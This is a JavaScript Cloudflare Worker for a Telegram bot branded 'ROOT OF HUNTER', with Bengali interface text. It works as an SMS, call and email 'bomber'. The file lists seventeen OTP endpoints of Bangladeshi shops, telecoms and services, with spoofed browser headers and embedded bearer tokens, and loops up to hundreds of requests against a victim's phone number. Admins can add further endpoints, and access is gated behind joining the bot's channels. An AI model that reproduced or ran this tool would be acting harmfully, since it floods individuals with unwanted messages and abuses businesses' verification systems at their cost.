const ADMIN_IDS = [7935325804];
const CHANNELS = ["@rootofhunter", "@Rootofhunter_V1"];
const MAX_LIMIT = 100;
const ADMIN_LIMIT = 500;

const DEFAULT_SMS_APIS = [
  // 1. binge.buzz (GET)
  {
    url: "https://web-api.binge.buzz/api/v3/otp/send/{number}",
    method: "GET",
    headers: {
      Host: "web-api.binge.buzz",
      Accept: "*/*",
      "Device-Type": "web",
      Authorization:
        "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdGF0dXMiOiJGcmVlIiwiY3JlYXRlZEF0IjoiY3JlYXRlIGRhdGUiLCJ1cGRhdGVkQXQiOiJ1cGRhdGUgZGF0ZSIsInR5cGUiOiJ0b2tlbiIsImRldlR5cGUiOiJ3ZWIiLCJleHRyYSI6IjMxNDE1OTI2IiwiaWF0IjoxNzAzODUwMjYxLCJleHAiOjE3MDQwMjMwNjF9.nCgP-U4r6CYuTO_i4Nz97YiaI2jsi45d2n-9ZQN3qt0",
      "User-Agent":
        "Mozilla/5.0 (Linux; Android 13; RMX3286 Build/SP1A.210812.016) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.43 Mobile Safari/537.36",
      Origin: "https://binge.buzz",
      "X-Requested-With": "mark.via.gp",
      Referer: "https://binge.buzz/",
    },
    data: {},
    api_type: "sms",
    is_active: true,
  },
  // 2. meenabazardev (POST)
  {
    url: "https://meenabazardev.com/api/mobile/front/send/otp?CellPhone={number}&type=login",
    method: "POST",
    headers: {
      "User-Agent": "Dart/3.2 (dart:io)",
      "Accept-Encoding": "gzip",
      "Content-Type": "application/json",
    },
    data: {},
    api_type: "sms",
    is_active: true,
  },
  // 3. sundora.com.bd (POST)
  {
    url: "https://api.sundora.com.bd/api/user/customer/",
    method: "POST",
    headers: {
      "User-Agent":
        "Mozilla/5.0 (Windows NT 8.0; Win64; x64; rv:131.0) Gecko/20100101 Firefox/131.0",
      Accept: "application/json, text/plain, */*",
      "Accept-Language": "en-US,en;q=0.5",
      Referer: "https://sundora.com.bd/",
      "My-Location": "BD",
      "Content-Type": "application/json",
      Origin: "https://sundora.com.bd",
      Connection: "keep-alive",
      "Sec-Fetch-Dest": "empty",
      "Sec-Fetch-Mode": "no-cors",
      "Sec-Fetch-Site": "same-site",
      TE: "trailers",
      Priority: "u=4",
      Pragma: "no-cache",
      "Cache-Control": "no-cache",
    },
    data: {
      customer: {
        email: "{email}",
        password: "#bUV?'3*N#7N}.g",
        password_confirmation: "#bUV?'3*N#7N}.g",
        phone: "+880{number_n0}",
        draft_order_id: null,
        first_name: "sdfgfd",
        last_name: "fgfd",
        note: { birthday: "", gender: "male" },
        withTimeout: true,
        newsletter_email: true,
        newsletter_sms: true,
      },
    },
    api_type: "sms",
    is_active: true,
  },
  // 4. kabbik.com (POST)
  {
    url: "https://api.kabbik.com/v1/auth/otpnew",
    method: "POST",
    headers: {
      Accept: "*/*",
      "Accept-Language": "en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6",
      "Cache-Control": "no-cache",
      Connection: "keep-alive",
      Origin: "https://kabbik.com",
      Referer: "https://kabbik.com/",
      "User-Agent":
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
      authorization:
        "Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyX2lkIjoiMjgyMCIsInJvbGUiOjEsImlhdCI6MTY2NTc0NjIyNX0.dSY47sipaGTI_OtsysFWw_kaKZKWHWRtp4vklstVgVc",
      "content-type": "application/json",
      "sec-ch-ua":
        '"Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"',
      "sec-ch-ua-mobile": "?0",
      "sec-ch-ua-platform": '"Windows"',
    },
    data: {
      msisdn: "88{number_n0}",
      currentTimeLong: 1703850261000,
      passKey: "qOQNBtVmoTTPVmfn",
    },
    api_type: "sms",
    is_active: true,
  },
  // 5. doctorlivebd.com (POST, form-urlencoded)
  {
    url: "https://doctorlivebd.com/api/patient/auth/otpsend",
    method: "POST",
    headers: {
      "User-Agent": "okhttp/4.10.0",
      Connection: "Keep-Alive",
      "Accept-Encoding": "gzip",
      "Content-Type": "application/x-www-form-urlencoded",
    },
    data: {
      country_code: "880",
      mobile: "{number_n0}",
    },
    api_type: "sms",
    is_active: true,
  },
  // 6. arogga.com (POST)
  {
    url: "https://api.arogga.com/auth/v1/sms/send/?f=web&b=Chrome&v=122.0.0.0&os=Windows&osv=10",
    method: "POST",
    headers: {
      authority: "api.arogga.com",
      accept: "*/*",
      "accept-language": "en-US,en;q=0.9",
      origin: "https://www.arogga.com",
      referer: "https://www.arogga.com/",
      "sec-ch-ua":
        '"Chromium";v="122", "Not(A:Brand";v="24", "Google Chrome";v="122"',
      "sec-ch-ua-mobile": "?0",
      "sec-ch-ua-platform": '"Windows"',
      "sec-fetch-dest": "empty",
      "sec-fetch-mode": "cors",
      "sec-fetch-site": "same-site",
      "user-agent":
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
      "Content-Type": "application/json",
    },
    data: {
      mobile: "{number}",
      fcmToken: "",
      referral: "",
    },
    api_type: "sms",
    is_active: true,
  },
  // 7. medha.info (POST)
  {
    url: "https://developer.medha.info/api/send-otp",
    method: "POST",
    headers: {
      "User-Agent": "Dart/3.2 (dart:io)",
      "Accept-Encoding": "gzip",
      "content-type": "application/json; charset=utf-8",
      authorization: "Bearer",
    },
    data: {
      phone: "880{number_n0}",
      is_register: "1",
    },
    api_type: "sms",
    is_active: true,
  },
  // 8. beautybooth.com.bd (POST)
  {
    url: "https://admin.beautybooth.com.bd/api/v2/auth/signup",
    method: "POST",
    headers: {
      "User-Agent": "Dart/2.19 (dart:io)",
      Accept: "application/json",
      "Accept-Encoding": "gzip",
      "Content-Type": "application/json; charset=utf-8",
    },
    data: { phone: "{number}" },
    api_type: "sms",
    is_active: true,
  },
  // 9. proiojon.com (POST)
  {
    url: "https://billing.proiojon.com/api/v1/auth/sign-up",
    method: "POST",
    headers: {
      accept: "*/*",
      "accept-language": "en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6",
      authorization: "Bearer null",
      "cache-control": "no-cache",
      "content-type": "application/json; charset=UTF-8",
      latitude: '"23.542089492895155"',
      longitude: '"89.1771454546833"',
      origin: "https://proiojon.com",
      referer: "https://proiojon.com/",
      "sec-ch-ua":
        '"Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"',
      "sec-ch-ua-mobile": "?0",
      "sec-ch-ua-platform": '"Windows"',
      "sec-fetch-dest": "empty",
      "sec-fetch-mode": "cors",
      "sec-fetch-site": "same-site",
      "user-agent":
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
      "x-localization": "en",
      zoneid: "[2]",
    },
    data: {
      name: "User",
      phone: "{number}",
      email: "{email}",
      password: "password123",
      ref_code: "",
    },
    api_type: "sms",
    is_active: true,
  },
  // 10. bikroy.com (GET)
  {
    url: "https://bikroy.com/data/phone_number_login/verifications/phone_login?phone={number}",
    method: "GET",
    headers: {
      accept: "application/json, text/plain, */*",
      "accept-language": "en",
      "application-name": "web",
      priority: "u=1, i",
      referer: "https://bikroy.com/en?login-modal=true&redirect-url=/en",
      "sec-ch-ua":
        '"Chromium";v="124", "Google Chrome";v="124", "Not-A.Brand";v="99"',
      "sec-ch-ua-mobile": "?0",
      "sec-ch-ua-platform": '"Windows"',
      "sec-fetch-dest": "empty",
      "sec-fetch-mode": "cors",
      "sec-fetch-site": "same-origin",
      "user-agent":
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
    },
    data: {},
    api_type: "sms",
    is_active: true,
  },
  // 11. bioscoopelive.com (POST)
  {
    url: "https://api-dynamic.bioscopelive.com/v2/auth/login?country=BD&platform=web&language=en",
    method: "POST",
    headers: {
      accept: "application/json",
      "accept-language": "en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6",
      authorization: "",
      "cache-control": "no-cache",
      "content-type": "application/json",
      origin: "https://www.bioscopeplus.com",
      referer: "https://www.bioscopeplus.com/",
      "sec-ch-ua":
        '"Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"',
      "sec-ch-ua-mobile": "?0",
      "sec-ch-ua-platform": '"Windows"',
      "sec-fetch-dest": "empty",
      "sec-fetch-mode": "cors",
      "sec-fetch-site": "cross-site",
      "user-agent":
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
    },
    data: { number: "+88{number_n0}" },
    api_type: "sms",
    is_active: true,
  },
  // 12. dressup.com.bd (POST)
  {
    url: "https://dressup.com.bd/wp-json/api/flutter_user/digits/send_otp",
    method: "POST",
    headers: {
      "User-Agent": "Dart/3.5 (dart:io)",
      "Accept-Encoding": "gzip",
      "content-type": "application/json; charset=utf-8",
    },
    data: {
      country_code: "+880",
      mobile: "{number_n0}",
      type: "login",
      whatsapp: false,
    },
    api_type: "sms",
    is_active: true,
  },
  // 13. quiztime.gamehubbd.com (POST)
  {
    url: "https://developer.quiztime.gamehubbd.com/api/v2.0/send-otp",
    method: "POST",
    headers: { "Content-Type": "application/json" },
    data: {
      country_code: "+88",
      phone: "{number_n0}",
    },
    api_type: "sms",
    is_active: true,
  },
  // 14. sundarbancourierltd.com (GraphQL POST)
  {
    url: "https://api-gateway.sundarbancourierltd.com/graphql",
    method: "POST",
    headers: {
      "Content-Type": "application/json",
      Host: "api-gateway.sundarbancourierltd.com",
      "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0)",
      "Accept-Language": "en-US,en;q=0.5",
      Referer: "https://customer.sundarbancourierltd.com/",
      Origin: "https://customer.sundarbancourierltd.com",
    },
    data: {
      operationName: "CreateAccessToken",
      variables: { accessTokenFilter: { userName: "{number}" } },
      query:
        "mutation CreateAccessToken($accessTokenFilter: AccessTokenInput!) { createAccessToken(accessTokenFilter: $accessTokenFilter) { message statusCode result { phone otpCounter __typename } __typename } }",
    },
    api_type: "sms",
    is_active: true,
  },
  // 15. pbs.com.bd (POST)
  {
    url: "https://apialpha.pbs.com.bd/api/OTP/generateOTP",
    method: "POST",
    headers: {
      accept: "*/*",
      "accept-language": "en-US,en;q=0.9,ru;q=0.8,zh-TW;q=0.7,zh;q=0.6",
      "cache-control": "no-cache",
      "content-type": "application/json",
      origin: "https://pbs.com.bd",
      referer: "https://pbs.com.bd/",
      "sec-ch-ua":
        '"Google Chrome";v="143", "Chromium";v="143", "Not A(Brand";v="24"',
      "sec-ch-ua-mobile": "?0",
      "sec-ch-ua-platform": '"Windows"',
      "sec-fetch-dest": "empty",
      "sec-fetch-mode": "cors",
      "sec-fetch-site": "same-site",
      "user-agent":
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
    },
    data: { userPhone: "{number}", otp: "" },
    api_type: "sms",
    is_active: true,
  },
  // 16. banglalink.net (POST)
  {
    url: "https://myblapi.banglalink.net/api/v1/send-otp",
    method: "POST",
    headers: { "Content-Type": "application/json" },
    data: { phone: "{number}" },
    api_type: "sms",
    is_active: true,
  },
  // 17. quizgiri.xyz (POST)
  {
    url: "https://developer.quizgiri.xyz:443/api/v2.0/send-otp",
    method: "POST",
    headers: { "Content-Type": "application/json" },
    data: { phone: "{number_n0}", country_code: "+880" },
    api_type: "sms",
    is_active: true,
  },
];

export default {
  async fetch(request, env, ctx) {
    if (request.method !== "POST") {
      return new Response("Worker is running", { status: 200 });
    }

    const token = env.BOT_TOKEN;
    if (!token) {
      return new Response("BOT_TOKEN missing", { status: 500 });
    }

    const kv = env.BOT_KV || null;
    const apiBase = `https://api.telegram.org/bot${token}`;

    const tg = async (method, payload) => {
      const res = await fetch(`${apiBase}/${method}`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify(payload),
      });
      return res.json();
    };

    const getState = async (userId) => {
      if (!kv) return null;
      const raw = await kv.get(`state:${userId}`);
      return raw ? JSON.parse(raw) : null;
    };

    const setState = async (userId, obj) => {
      if (!kv) return;
      await kv.put(`state:${userId}`, JSON.stringify(obj), { expirationTtl: 3600 });
    };

    const clearState = async (userId) => {
      if (!kv) return;
      await kv.delete(`state:${userId}`);
    };

    const getApis = async () => {
      if (!kv) return DEFAULT_SMS_APIS;
      const raw = await kv.get("apis_list");
      if (!raw) {
        await kv.put("apis_list", JSON.stringify(DEFAULT_SMS_APIS));
        return DEFAULT_SMS_APIS;
      }
      return JSON.parse(raw);
    };

    const saveApis = async (list) => {
      if (!kv) return;
      await kv.put("apis_list", JSON.stringify(list));
    };

    const isUserJoined = async (userId) => {
      for (const channel of CHANNELS) {
        try {
          const res = await tg("getChatMember", { chat_id: channel, user_id: userId });
          if (res.ok && res.result) {
            const status = res.result.status;
            if (status === "left" || status === "kicked") {
              return false;
            }
          }
        } catch {
          // ignore channel error
        }
      }
      return true;
    };

    const sendMainMenu = async (chatId, userId) => {
      const isAdmin = ADMIN_IDS.includes(userId);
      const keyboard = [
        [
          { text: "📱 SMS Boom", callback_data: "sms" },
          { text: "📞 Call Boom", callback_data: "call" },
        ],
        [{ text: "📧 Email Boom", callback_data: "email" }],
      ];
      if (isAdmin) {
        keyboard.push([{ text: "🛠 Admin Panel", callback_data: "admin" }]);
      }
      await tg("sendMessage", {
        chat_id: chatId,
        text: "🔥 *ROOT OF HUNTER*\nঅপশন বেছে নিন:",
        parse_mode: "Markdown",
        reply_markup: { inline_keyboard: keyboard },
      });
    };

    const runRequests = async (chatId, messageId, target, apis, count) => {
      let success = 0;
      let fail = 0;
      const numberRaw = String(target).trim();
      const numberNoZero = numberRaw.replace(/^0+/, "");
      const email = `${numberRaw}@example.com`;

      const replacePlaceholders = (str) =>
        String(str)
          .replaceAll("{number}", numberRaw)
          .replaceAll("{number_n0}", numberNoZero)
          .replaceAll("{email}", email);

      for (let i = 1; i <= count; i++) {
        const api = apis[(i - 1) % apis.length];
        let serverRes = "";

        try {
          const finalUrl = replacePlaceholders(api.url);
          const headers = { ...(api.headers || {}) };
          delete headers.Host;
          delete headers.host;
          const method = (api.method || "GET").toUpperCase();

          const fetchOptions = {
            method,
            headers,
          };

          if (method === "POST") {
            const rawData =
              typeof api.data === "string" ? api.data : JSON.stringify(api.data || {});
            const replacedData = replacePlaceholders(rawData);
            const contentType =
              headers["Content-Type"] || headers["content-type"] || "application/json";

            if (contentType.includes("application/x-www-form-urlencoded")) {
              const parsed = JSON.parse(replacedData || "{}");
              fetchOptions.body = new URLSearchParams(parsed).toString();
            } else {
              fetchOptions.body = replacedData;
            }
          }

          const resp = await fetch(finalUrl, fetchOptions);
          const bodyText = await resp.text();
          serverRes = `HTTP ${resp.status} | ${bodyText.slice(0, 40)}`;
          if (resp.ok) {
            success++;
          } else {
            fail++;
          }
        } catch (err) {
          serverRes = `Error: ${String(err.message || err).slice(0, 30)}`;
          fail++;
        }

        if (i % 2 === 0 || i === count) {
          const progressText =
            `📊 *অ্যাডভান্সড লাইভ ট্র্যাকিং*\n━━━━━━━━━━━━━━━━━━━━\n` +
            `🎯 টার্গেট: \`${numberRaw}\`\n` +
            `🔢 রিকোয়েস্ট: \`${i}/${count}\`\n` +
            `✅ সফল: \`${success}\`  ❌ ব্যর্থ: \`${fail}\`\n` +
            `━━━━━━━━━━━━━━━━━━━━\n` +
            `📡 *সার্ভার রেসপন্স:*\n\`${serverRes}...\``;

          await tg("editMessageText", {
            chat_id: chatId,
            message_id: messageId,
            text: progressText,
            parse_mode: "Markdown",
          });
        }

        await new Promise((r) => setTimeout(r, 250));
      }

      await tg("sendMessage", {
        chat_id: chatId,
        text: `🎯 *${numberRaw}* এর প্রসেস শেষ।`,
        parse_mode: "Markdown",
      });
    };

    let update;
    try {
      update = await request.json();
    } catch {
      return new Response("Invalid JSON", { status: 400 });
    }

    const chatId =
      update.message?.chat?.id ?? update.callback_query?.message?.chat?.id;
    const userId =
      update.message?.from?.id ?? update.callback_query?.from?.id;
    const messageId =
      update.message?.message_id ?? update.callback_query?.message?.message_id;
    const text = (update.message?.text ?? "").trim();
    const callbackData = update.callback_query?.data ?? "";
    const callbackId = update.callback_query?.id ?? "";

    if (!chatId || !userId) {
      return new Response("OK", { status: 200 });
    }

    const joined = await isUserJoined(userId);
    if (!joined && text !== "/start" && callbackData !== "check_join") {
      await tg("sendMessage", {
        chat_id: chatId,
        text: "🛑 *এক্সেস ডিনাইড!*\n\nবটটি ব্যবহার করতে আমাদের চ্যানেলে জয়েন থাকতে হবে।",
        parse_mode: "Markdown",
        reply_markup: {
          inline_keyboard: [
            [{ text: "📢 Channel 1", url: "https://t.me/rootofhunter" }],
            [{ text: "📢 Channel 2", url: "https://t.me/Rootofhunter_V1" }],
            [{ text: "✅ Joined / জয়েন করেছি", callback_data: "check_join" }],
          ],
        },
      });
      return new Response("OK", { status: 200 });
    }

    if (callbackId) {
      await tg("answerCallbackQuery", { callback_query_id: callbackId });

      if (callbackData === "check_join") {
        if (await isUserJoined(userId)) {
          await tg("deleteMessage", { chat_id: chatId, message_id: messageId });
          await sendMainMenu(chatId, userId);
        } else {
          await tg("sendMessage", {
            chat_id: chatId,
            text: "❌ আপনি এখনো চ্যানেলে জয়েন করেননি।",
          });
        }
        return new Response("OK", { status: 200 });
      }

      if (callbackData === "sms" || callbackData === "call" || callbackData === "email") {
        await setState(userId, { type: callbackData, step: "awaiting_target" });
        await tg("sendMessage", {
          chat_id: chatId,
          text: `🎯 ${callbackData.toUpperCase()} এর জন্য টার্গেট দিন:`,
        });
        return new Response("OK", { status: 200 });
      }

      if (callbackData === "admin" && ADMIN_IDS.includes(userId)) {
        await tg("sendMessage", {
          chat_id: chatId,
          text: "🛠 *ADMIN SETTINGS*",
          parse_mode: "Markdown",
          reply_markup: {
            inline_keyboard: [
              [
                { text: "➕ Add API", callback_data: "add_api" },
                { text: "❌ Del API", callback_data: "del_api" },
              ],
              [{ text: "📋 List APIs", callback_data: "list_apis" }],
              [{ text: "🔙 Back", callback_data: "back_main" }],
            ],
          },
        });
        return new Response("OK", { status: 200 });
      }

      if (callbackData === "back_main") {
        await clearState(userId);
        await sendMainMenu(chatId, userId);
        return new Response("OK", { status: 200 });
      }

      if (callbackData === "add_api" && ADMIN_IDS.includes(userId)) {
        await setState(userId, { step: "add_api_url" });
        await tg("sendMessage", {
          chat_id: chatId,
          text: "➕ API URL দিন (যেখানে {number} বা {email} ব্যবহার করতে পারেন):",
        });
        return new Response("OK", { status: 200 });
      }

      if (callbackData === "del_api" && ADMIN_IDS.includes(userId)) {
        const apis = await getApis();
        if (!apis.length) {
          await tg("sendMessage", { chat_id: chatId, text: "❌ কোনো API নেই।" });
          return new Response("OK", { status: 200 });
        }
        let msg = "🆔 যে API ডিলিট করতে চান তার নম্বর (1, 2...) দিন:\n";
        apis.forEach((a, idx) => {
          msg += `\`${idx + 1}\` - ${String(a.url).slice(0, 50)}...\n`;
        });
        await setState(userId, { step: "del_api_id" });
        await tg("sendMessage", { chat_id: chatId, text: msg, parse_mode: "Markdown" });
        return new Response("OK", { status: 200 });
      }

      if (callbackData === "list_apis" && ADMIN_IDS.includes(userId)) {
        const apis = await getApis();
        if (!apis.length) {
          await tg("sendMessage", { chat_id: chatId, text: "❌ কোনো API নেই।" });
          return new Response("OK", { status: 200 });
        }
        let msg = "📋 *API তালিকা:*\n";
        apis.forEach((a, idx) => {
          msg += `\`${idx + 1}\` | ${a.method} | ${a.api_type} | ${String(a.url).slice(0, 55)}...\n`;
        });
        await tg("sendMessage", { chat_id: chatId, text: msg, parse_mode: "Markdown" });
        return new Response("OK", { status: 200 });
      }
    }

    if (text === "/start") {
      await clearState(userId);
      await sendMainMenu(chatId, userId);
      return new Response("OK", { status: 200 });
    }

    const state = await getState(userId);
    if (state) {
      if (state.step === "add_api_url" && ADMIN_IDS.includes(userId)) {
        await setState(userId, { ...state, api_url: text, step: "add_api_method" });
        await tg("sendMessage", { chat_id: chatId, text: "🔧 HTTP Method দিন (GET/POST):" });
        return new Response("OK", { status: 200 });
      }

      if (state.step === "add_api_method" && ADMIN_IDS.includes(userId)) {
        const method = text.toUpperCase();
        if (!["GET", "POST"].includes(method)) {
          await tg("sendMessage", { chat_id: chatId, text: "❌ শুধু GET বা POST দিন।" });
          return new Response("OK", { status: 200 });
        }
        await setState(userId, { ...state, api_method: method, step: "add_api_headers" });
        await tg("sendMessage", {
          chat_id: chatId,
          text: '📋 Headers দিন (JSON ফরম্যাটে, যেমন {"key":"value"}), অথবা {} দিন:',
        });
        return new Response("OK", { status: 200 });
      }

      if (state.step === "add_api_headers" && ADMIN_IDS.includes(userId)) {
        try {
          const parsedHeaders = JSON.parse(text);
          await setState(userId, {
            ...state,
            api_headers: parsedHeaders,
            step: "add_api_data",
          });
          await tg("sendMessage", {
            chat_id: chatId,
            text: "📦 Data দিন (JSON ফরম্যাটে), GET হলে {} দিন:",
          });
        } catch {
          await tg("sendMessage", { chat_id: chatId, text: "❌ ভ্যালিড JSON দিন।" });
        }
        return new Response("OK", { status: 200 });
      }

      if (state.step === "add_api_data" && ADMIN_IDS.includes(userId)) {
        try {
          const parsedData = JSON.parse(text);
          await setState(userId, {
            ...state,
            api_data: parsedData,
            step: "add_api_type",
          });
          await tg("sendMessage", {
            chat_id: chatId,
            text: "📱 API টাইপ দিন (sms/call/email):",
          });
        } catch {
          await tg("sendMessage", { chat_id: chatId, text: "❌ ভ্যালিড JSON দিন।" });
        }
        return new Response("OK", { status: 200 });
      }

      if (state.step === "add_api_type" && ADMIN_IDS.includes(userId)) {
        const apiType = text.toLowerCase();
        if (!["sms", "call", "email"].includes(apiType)) {
          await tg("sendMessage", {
            chat_id: chatId,
            text: "❌ শুধু sms, call বা email দিন।",
          });
          return new Response("OK", { status: 200 });
        }
        const apis = await getApis();
        apis.push({
          url: state.api_url,
          method: state.api_method,
          headers: state.api_headers,
          data: state.api_data,
          api_type: apiType,
          is_active: true,
        });
        await saveApis(apis);
        await clearState(userId);
        await tg("sendMessage", { chat_id: chatId, text: "✅ API সফলভাবে যোগ করা হয়েছে!" });
        await sendMainMenu(chatId, userId);
        return new Response("OK", { status: 200 });
      }

      if (state.step === "del_api_id" && ADMIN_IDS.includes(userId)) {
        const idx = parseInt(text, 10) - 1;
        const apis = await getApis();
        if (idx >= 0 && idx < apis.length) {
          apis.splice(idx, 1);
          await saveApis(apis);
          await clearState(userId);
          await tg("sendMessage", { chat_id: chatId, text: "✅ API ডিলিট করা হয়েছে।" });
        } else {
          await tg("sendMessage", { chat_id: chatId, text: "❌ ভুল নম্বর।" });
        }
        await sendMainMenu(chatId, userId);
        return new Response("OK", { status: 200 });
      }

      if (state.step === "awaiting_target") {
        await setState(userId, { ...state, target: text, step: "awaiting_count" });
        const limit = ADMIN_IDS.includes(userId) ? ADMIN_LIMIT : MAX_LIMIT;
        await tg("sendMessage", {
          chat_id: chatId,
          text: `🔢 সংখ্যা দিন (সর্বোচ্চ ${limit}):`,
        });
        return new Response("OK", { status: 200 });
      }

      if (state.step === "awaiting_count") {
        const limit = ADMIN_IDS.includes(userId) ? ADMIN_LIMIT : MAX_LIMIT;
        let count = parseInt(text, 10);
        if (!count || count < 1) count = 1;
        if (count > limit) count = limit;

        const allApis = await getApis();
        const matchingApis = allApis.filter(
          (a) => a.api_type === state.type && a.is_active !== false
        );

        await clearState(userId);

        if (!matchingApis.length) {
          await tg("sendMessage", {
            chat_id: chatId,
            text: "⚠️ এই ধরণের API পাওয়া যায়নি!",
          });
          return new Response("OK", { status: 200 });
        }

        const initMsg = await tg("sendMessage", {
          chat_id: chatId,
          text: "⏳ সংযোগ করা হচ্ছে...",
        });

        if (initMsg.ok && initMsg.result) {
          ctx.waitUntil(
            runRequests(chatId, initMsg.result.message_id, state.target, matchingApis, count)
          );
        }
        return new Response("OK", { status: 200 });
      }
    }

    await tg("sendMessage", {
      chat_id: chatId,
      text: "❌ দয়া করে /start দিয়ে শুরু করুন।",
    });

    return new Response("OK", { status: 200 });
  },
};
